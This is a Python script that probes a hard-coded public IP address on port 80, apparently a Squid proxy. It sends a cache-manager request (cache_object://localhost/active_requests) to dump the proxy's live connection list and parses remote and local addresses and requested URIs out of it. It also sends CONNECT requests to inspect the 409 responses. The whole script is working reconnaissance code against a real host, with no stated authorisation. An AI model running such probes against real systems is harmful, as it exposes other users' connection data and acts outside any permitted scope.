import socket, time, re

IP = '52.49.32.208'
socks = []
for req in [b'', b'CONNECT example.com:443 HTTP/1.0\r\n\r\n', b'GET http://example.com/ HTTP/1.1\r\nHost: example.com\r\n\r\n']:
    s = socket.create_connection((IP, 80), timeout=5)
    s.settimeout(15)
    if req:
        s.sendall(req)
    socks.append(s)
time.sleep(2.0)

# mgr active_requests
m = socket.create_connection((IP, 80), timeout=5)
m.settimeout(15)
m.sendall(b'GET cache_object://localhost/active_requests HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n')
d = b''
while True:
    try:
        x = m.recv(65536)
    except socket.timeout:
        break
    if not x:
        break
    d += x
    if len(d) > 120000:
        break
m.close()
body = d.split(b'\r\n\r\n', 1)[1] if b'\r\n\r\n' in d else d
txt = body.decode('utf8', 'replace')
print('ACTLEN', len(txt))

# list all remote/local/uri triples
blocks = re.split(r'\n(?=Connection: )', txt)
pairs = []
for b in blocks:
    rem = re.search(r'^\s*remote:\s*(\S+)', b, re.M)
    loc = re.search(r'^\s*local:\s*(\S+)', b, re.M)
    uri = re.search(r'^\s*uri\s+(.*)$', b, re.M)
    desc = re.search(r'FD desc:\s*(.*)$', b, re.M)
    if rem or loc:
        pairs.append((rem.group(1) if rem else '-', loc.group(1) if loc else '-', (uri.group(1).strip() if uri else '')[:60], (desc.group(1).strip() if desc else '')[:30]))
print('BLOCKS', len(pairs))
for p in pairs[:25]:
    print('BLK', p)

# Close our sockets and check 409 full body
for s in socks:
    try: s.close()
    except Exception: pass

def one(data, to=12):
    try:
        s = socket.create_connection((IP, 80), timeout=5); s.settimeout(to)
        s.sendall(data)
        r = b''
        while True:
            try: x = s.recv(4096)
            except socket.timeout: break
            if not x: break
            r += x
            if len(r) > 4000: break
        s.close(); return r
    except Exception as e:
        return ('ERR %s %s' % (type(e).__name__, str(e)[:40])).encode()

r = one(b'CONNECT example.com:443 HTTP/1.1\r\nHost: 52.49.32.208\r\nUser-Agent: x\r\n\r\n')
print('FULL409 len', len(r))
print('FULL409', r.decode('latin1', 'replace').replace('\r\n', '|')[:900])
print('DONE')
